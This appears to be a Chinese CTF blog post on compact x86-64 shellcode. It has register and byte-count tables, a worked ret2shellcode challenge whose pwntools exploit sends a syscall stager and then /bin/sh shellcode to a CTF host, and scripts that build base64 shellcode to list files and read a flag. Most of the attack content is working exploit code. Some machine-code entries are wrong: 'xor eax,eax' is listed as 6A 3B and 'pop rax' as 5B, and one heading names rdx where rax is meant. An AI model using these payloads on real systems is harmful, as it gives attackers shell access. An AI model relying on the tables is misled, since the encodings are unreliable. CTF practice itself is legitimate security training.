+++
date = '2026-11-06T20:08:49+08:00'
draft = false
title = 'Shellcode'
tags = ["shellcode","汇编"]
categories = ["CTF"]
summary = "当遇到的ret2shellcode题型越来越难以一次性通过`shellcraft`来解决，我们需要对汇编进行更深入的学习......"
+++

## 清零rax/ezx

|汇编|字节数|用途|
|---|---|---|
|xor rax,rax|3字节|清零（一般不用）|
|xor eax,eax|2字节|清零（高位也清）|

## 清零rdx

| 汇编          | 字节数 | 用途           |
| ----------- | --- | ------------ |
| cdq         | 1字节 | rax非负时，rdx清零 |
| xor edx,edx | 2字节 | 清零rdx        |
| xor rdx,rdx | 3字节 | 清零rdx        |

补充：再`x86-64`下，任何对32位寄存器的写入都会自动把高32位清零，因此`xor edx,edx`（机器码`31 D2`,2字节）同样能完整清零rdx，比`xor rdx,rdx`还少1字节，也是常用替代方案

## 赋值rdx为59

当我们试图调用`execve`时,需要往寄存器rax传入59，有如下三种方式：

|汇编|字节数|机器码|
|---|---|---|
|mov eax,59|5字节|B8 3B 00 00 00|

一共5字节

|汇编|字节数|机器码|
|---|---|---|
|xor eax,eax|2字节|6A 3B|
|mov al,59|2字节|B0 3B|

一共4字节

|汇编|字节数|机器码|
|---|---|---|
|push 59|2字节|6A 3B|
|pop rax|1字节|5B|

（注意这里不可以写成eax，因为不合规）

一共3字节

所以用哪个还要说吗

## 常见寄存器

| 64位 | 32位 | 16位 | 低8位 | 高8位 |
| --- | --- | --- | --- | --- |
| rax | eax | ax  | al  | ah  |
| rbx | ebx | bx  | bl  | bh  |
| rcx | ecx | cx  | cl  | ch  |
| rdx | edx | dx  | dl  | dh  |
| rsi | esi | si  | sil | --- |
| rdi | edi | di  | dil | --- |

## 例题
本题来自MYCTF
```C
int __fastcall main(int argc, const char **argv, const char **envp)
{
  void *buf; // [rsp+28h] [rbp-8h]

  buf = mmap(0LL, 0x1000uLL, 7, 34, -1, 0LL);
  if ( buf == (void *)-1LL )
  {
    perror("mmap");
    return 1;
  }
  else
  {
    read(0, buf, 2uLL);
    ((void (__fastcall *)(_QWORD, void *, __int64))buf)(0LL, buf, 1280LL);
    munmap(buf, 0x1000uLL);
    return 0;
  }
```

```c
.text:00000000004011AF loc_4011AF:                             ; CODE XREF: main+41↑j
.text:00000000004011AF                 mov     rax, [rbp+buf]
.text:00000000004011B3                 mov     edx, 2          ; nbytes
.text:00000000004011B8                 mov     rsi, rax        ; buf
.text:00000000004011BB                 mov     edi, 0          ; fd
.text:00000000004011C0                 call    _read
.text:00000000004011C5                 mov     rcx, [rbp+buf]
.text:00000000004011C9                 mov     eax, 0
.text:00000000004011CE                 mov     edi, 0
.text:00000000004011D3                 mov     rsi, rcx
.text:00000000004011D6                 mov     edx, 500h
.text:00000000004011DB                 call    rcx
.text:00000000004011DD                 mov     rax, [rbp+buf]
.text:00000000004011E1                 mov     esi, 1000h      ; len
.text:00000000004011E6                 mov     rdi, rax        ; addr
.text:00000000004011E9                 call    _munmap
.text:00000000004011EE                 mov     eax, 0
```

注意到虽然只能读2个字节，但是在call rcx之前已经把eax清空，且参数已经安排好，所以第一阶段只要syscall，第二阶段再攻击

```python
#!/usr/bin/env python3
from pwn import *
context.arch = "amd64"
context.log_level = "info"
io = remote('nc1.ctfplus.cn',16956)
# execve("/bin/sh", NULL, NULL)
'''
shellcode = asm(
    """
    xor esi, esi
    push rsi
    mov rdi, 0x68732f6e69622f
    push rdi
    mov rdi, rsp
    xor edx, edx
    xor eax, eax
    mov al, 59
    syscall
    """
)
或者
shellcode = asm(
    '''
    xor  rsi, rsi
    push rsi       
    mov  rbx, 0x68732f6e69622f
    push rbx
    push rsp
    pop  rdi      
    push 0x3b
    pop  rax         
    cdq               
    syscall
    '''
)
'''
shellcode = asm(shellcraft.sh())
io.send(b"\x0f\x05" + b"\x90\x90" + shellcode)
io.interactive()
```

## 一些网页题

### 标准流程

pwntools 生成汇编 -> 汇编器汇编 -> base64 -> POST

1. ls -la
```python
src = shellcraft.amd64.linux.execve('/bin/sh', ['/bin/sh', '-c', 'ls -la /app'], 0)

print("=== generated asm ===")

print(src)

print("=== base64 payload ===")

print(base64.b64encode(asm(src)).decode())
```

2. cat
```python
src = shellcraft.amd64.linux.cat('/app/flag')

print("=== generated asm ===")

print(src)

sc = asm(src, cache_dir=None) if False else asm(src)

payload = base64.b64encode(sc).decode()

print("=== base64 payload ===")

print(payload)
```

3. pwd

```python
src = shellcraft.amd64.linux.execve('/bin/sh', ['/bin/sh', '-c', 'pwd'], 0)
```

4. 混合

```python
# 先 cd 到上一层，再 ls
cmd = "cd .. && ls -la"
src = shellcraft.amd64.linux.execve('/bin/sh', ['/bin/sh', '-c', cmd], 0)
```
### 完整EXP

```python
from pwn import *

import base64, requests, re

context.clear(arch='amd64', os='linux')

URL = ""

# 标准流程：pwntools 生成汇编 -> 汇编器汇编 -> base64 -> POST

src = shellcraft.amd64.linux.cat('/app/flag')

print("=== generated asm ===")

print(src)

sc = asm(src, cache_dir=None) if False else asm(src)

payload = base64.b64encode(sc).decode()

print("=== base64 payload ===")

print(payload)

  
#r = requests.post(URL, data={"sh": payload}, timeout=30)

#m = re.search(r"<pre[^>]*>(.*?)</pre>", r.text, re.S)

#print("=== remote output ===")

#print(m.group(1) if m else r.text[-500:])

src = shellcraft.amd64.linux.execve('/bin/sh', ['/bin/sh', '-c', 'ls -la /app'], 0)

print("=== generated asm ===")

print(src)

print("=== base64 payload ===")

print(base64.b64encode(asm(src)).decode())
```